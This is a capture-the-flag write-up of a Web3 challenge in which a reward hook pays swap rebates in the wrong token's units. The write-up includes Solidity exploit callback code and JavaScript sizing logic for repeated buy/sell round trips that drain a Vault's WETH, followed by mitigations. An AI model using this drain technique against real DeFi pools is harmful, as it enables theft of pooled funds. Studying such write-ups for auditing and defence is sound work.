# Hook's Exchange Service

**Connect with Me:** [LinkedIn](https://www.linkedin.com/in/abdelrhman-islam) | [YouTube](https://www.youtube.com/@3brhman_Islam) | [GitHub](https://github.com/AbdelrhmanIslam) | [Medium](https://medium.com/@abdelrhman.islam)

![Original diagram comparing Hook rebates with pool reserve accounting](./hooks-exchange-service.svg)

*Original illustration based on the writeup's cited [Solidity security guidance](https://docs.soliditylang.org/en/latest/security-considerations.html) and [EIP-1153](https://eips.ethereum.org/EIPS/eip-1153); not a reproduced figure.*

## Summary

**Category:** Web3  
**Goal:** reduce the Vault's real WETH balance below `1 ether`  
**Root cause:** `RewardHook` returns a rebate in the output-token denomination of every swap, while rebates are calculated from raw input-token units. This mixes NITE wei and WETH wei and makes the sell-leg rebate abnormally valuable.

The Vault updates virtual reserves using the AMM output and records a signed delta, but the Hook rebate is not reflected consistently in both reserve and ERC-20 accounting. Repeating a buy/sell round trip lets the caller withdraw more WETH than the pool's reserve changes account for.

## Preconditions

- The Vault is unlocked, which is required by `swap()`, `settle()`, and `take()`.
- The pool has both reserves and is initialized.
- The exploit contract can supply WETH and has approvals for WETH and NITE on the Vault.
- The pool fee is nonzero and the Hook is called by the Vault.
- The challenge's solve condition is:

```solidity
return weth.balanceOf(address(vault)) < 1 ether;
```

## Contract map

| Contract | Responsibility |
|---|---|
| `Vault` | Holds both ERC-20 reserves, implements unlock/swap/settle/take, and tracks signed deltas |
| `RewardHook` | Computes a transient rebate during `beforeSwap` and returns it during `afterSwap` |
| `WETH` | ERC-20-style wrapped Ether used by the pool |
| `NITE` | ERC-20-style challenge token |
| `Setup` | Seeds 100 WETH and 100,000 NITE and exposes the solve predicate |

The pool key identifies `token0`, `token1`, the Hook, and the 3000-ppm fee.

## Relevant Vault logic

Swaps are valid only inside `unlock()`:

```solidity
require(!isLocked);
tstore(LOCK, 1);
IUnlockCallback(msg.sender).unlockCallback(data);
require(nzCount == 0, "unsettled");
tstore(LOCK, 0);
```

The callback must settle or take every nonzero delta before the unlock closes.

For a constant-product swap, the Vault:

1. Calls `beforeSwap`.
2. Applies the input fee.
3. Updates reserves with the full input and the calculated output.
4. Calls `afterSwap`.
5. Adjusts the output delta by the Hook return value.
6. Credits the input/output sides to `deltas[token][msg.sender]`.

The relevant reserve update is independent of the Hook return:

```solidity
uint256 out = (reserveOut * inpAfterFee) /
              (reserveIn + inpAfterFee);

reserveIn  += inp;
reserveOut -= out;

int256 hd = hook.afterSwap(..., int256(out));
if (zeroForOne) a1 -= hd;
else            a0 -= hd;
```

After the callback completes, `_close()` must process each delta:

- Negative delta: `settle()` pays ERC-20 input debt to the Vault.
- Positive delta: `take()` transfers ERC-20 output credit to the caller.

```solidity
mapping(address => mapping(address => int256)) public deltas;
```

## Relevant Hook logic

`beforeSwap` stores a rebate in transient storage:

```solidity
rebate = uint256(amt) * key.fee / 1e6 / 2;
tstore(REBATE_SLOT, rebate);
```

`afterSwap` clears that value and returns it as an additional negative output delta:

```solidity
rebate = tload(REBATE_SLOT);
tstore(REBATE_SLOT, 0);
return int256(rebate);
```

The transient implementation is an EIP-1153-style transient-storage pattern; the challenge's key bug is still the rebate-unit mismatch and reserve/delta divergence, not transient storage itself. See [EIP-1153: Transient Storage Opcodes](https://eips.ethereum.org/EIPS/eip-1153).

The bug is in units. `amt` is expressed in the input token's smallest unit, but `rebate` is returned in the output token's smallest unit. The two 18-decimal tokens have nominally consistent decimals, so a numerical unit mismatch is not obvious. It becomes severe because the pool's exchange rate differs from 1:1.

## Token-unit mismatch

The Setup seeds roughly:

```text
100 WETH
100,000 NITE
```

That is a pool price of approximately:

```text
1 WETH = 1,000 NITE
```

For a 3000-ppm fee:

```text
fee = 0.003
rebate = 1/2 * 0.003 * input = 0.0015 * input
```

On a WETH-to-NITE buy:

```text
input units = WETH wei
rebate units = NITE wei
```

Numerically, a rebate of `0.0015 * WETH-in` is tiny relative to NITE output because NITE has a much larger quantity in the pool.

On a NITE-to-WETH sell:

```text
input units = NITE wei
rebate units = WETH wei
```

Here the same numerical rebate is instead valued as WETH. If the sell input is approximately `1,000 * W`, the WETH rebate is approximately:

```text
0.0015 * 1,000 * W = 1.5 * W WETH
```

No conversion is made to a fraction of the actual output token value.

## Reserve divergence

The pool stores reserves in address-sorted `token0`/`token1` order. For clarity,
let \(R_W\) and \(R_N\) denote its WETH and NITE reserves regardless of which
token is `token0`; the exploit reads the pool key and chooses the matching swap
direction.

The exact AMM math is:

```text
eff = input * (1e6 - fee) / 1e6
out = reserveOut * eff / (reserveIn + eff)
```

The buy leg updates reserves and returns NITE:

```text
NITE fair output = AMM output
NITE rebate     = Hook rebate
R_W             += W
R_N             -= AMM output
```

The sell leg receives the NITE amount as input:

```text
WETH fair output = AMM output
WETH rebate      = Hook rebate
R_N              += NITE input
R_W              -= AMM output
```

The Vault pays:

```text
WETH payout = fair WETH output + WETH Hook rebate
```

But its reserve is only reduced by the fair WETH output. Therefore, for the exploited direction:

```text
real vault WETH -= fair output
real vault WETH -= rebate
virtual R_W      -= fair output
```

The missing rebate is not reflected in the pool reserve. In accounting form:

```text
real_balance = R_W - accumulated_unrecorded_rebates
```

A small seed round demonstrates the mismatch:

```text
WETH input       0.01
fair WETH output 0.009940110909529463
WETH rebate      0.014953531635139226
total payout     0.024893642544668689
```

The payout is roughly `2.49 * WETH input`, while the buy/sell AMM output alone would be approximately the original input.

## Exploit flow

```mermaid
flowchart TD
  A[Fund exploit with WETH] --> B[Vault.unlock]
  B --> C[Leg 1: swap WETH to NITE]
  C --> D[Collect NITE output and close deltas]
  D --> E[Leg 2: swap NITE to WETH]
  E --> F[Hook adds raw NITE units as WETH rebate]
  F --> G[Collect WETH fair output plus rebate]
  G --> H[Repeat with larger live WETH balance]
  H --> I[Vault real WETH falls below 1 ether]
```

The exploit callback performs both legs and closes all deltas after each leg:

```solidity
function unlockCallback(bytes calldata data) external returns (bytes memory) {
    require(msg.sender == address(vault));
    uint256 wethIn = abi.decode(data, (uint256));

    vault.swap(key, wethIsToken0, int256(wethIn));
    closeAll();

    uint256 niteOut = nite.balanceOf(address(this));
    vault.swap(key, !wethIsToken0, int256(niteOut));
    closeAll();
}
```

The callback sells the entire NITE balance, including any buy-leg rebate, to make the second-leg rebate as large as possible. `_closeAll()` selects each signed delta:

```solidity
if (d < 0) vault.settle(token);
else if (d > 0) vault.take(token, uint256(d));
```

## Integer-safe sizing

Solidity arithmetic uses floor division. The exploit can model the two legs in integer units and size each cycle by live state:

```javascript
const PPM = 1_000_000n;
const FEE = 3_000n;

function ammOut(rIn, rOut, amount) {
  const effective = amount * (PPM - FEE) / PPM;
  return rOut * effective / (rIn + effective);
}

function rebate(amount) {
  return (amount * FEE / PPM) / 2n;
}
```

Before a cycle, read the real WETH balance and the exploit WETH balance. If the modeled payout would exceed the real Vault balance, binary-search for the largest input whose payout remains affordable.

Repeat until `weth.balanceOf(vault) < 1 ether`.

The final rounds become constrained by the remaining Vault balance rather than the exploit balance. This produces an increasing real-balance drain until the challenge threshold is crossed.

## Validation

Validation should establish:

1. `1 ether` of the same Vault hold condition is reproducible from source.
2. The buy leg updates virtual reserves and pays the NITE rebate.
3. The sell leg pays both a constant-product WETH output and the raw NITE rebate as WETH.
4. The Vault's real WETH transfer exceeds its virtual reserve reduction.
5. `take()` succeeds as long as the Vault ERC-20 balance can satisfy the swapper's positive delta.
6. The next live read of `weth.balanceOf(vault)` is below `1 ether`.

The supplied run recorded `isSolved() == true` with the Vault below the
one-WETH threshold. Instance addresses and transaction identifiers are
intentionally omitted because they are deployment-specific.

## Mitigation

1. Compute and return Hook rebates in terms of the actual output token and current exchange rate.
2. Update virtual reserves and real ERC-20 balances atomically with the same effective result.
3. Add a conservation check: reserve assumptions and actual token balances must not diverge beyond expected fees, rebates, and rounding.
4. Define rebating as an explicit fee discount or output-token asset amount rather than an integer copied from the input leg.
5. Use fixed-point arithmetic and test both swap directions for unit consistency.
6. Fuzz and invariant-test reserves, deltas, balances, and replayed round trips.
7. Bound Hook output to the output token's maximum acceptable value and reject inconsistent deltas.
8. Audit against the Solidity security guidance, including external calls and accounting invariants: [Solidity Security Considerations](https://docs.soliditylang.org/en/latest/security-considerations.html).

## References

- [GitHub Docs — Creating diagrams](https://docs.github.com/en/get-started/writing-on-github/working-with-advanced-formatting/creating-diagrams)
- [Solidity Security Considerations](https://docs.soliditylang.org/en/latest/security-considerations.html)
- [EIP-1153: Transient Storage Opcodes](https://eips.ethereum.org/EIPS/eip-1153)

---

**Connect with Me:** [LinkedIn](https://www.linkedin.com/in/abdelrhman-islam) | [YouTube](https://www.youtube.com/@3brhman_Islam) | [GitHub](https://github.com/AbdelrhmanIslam) | [Medium](https://medium.com/@abdelrhman.islam)
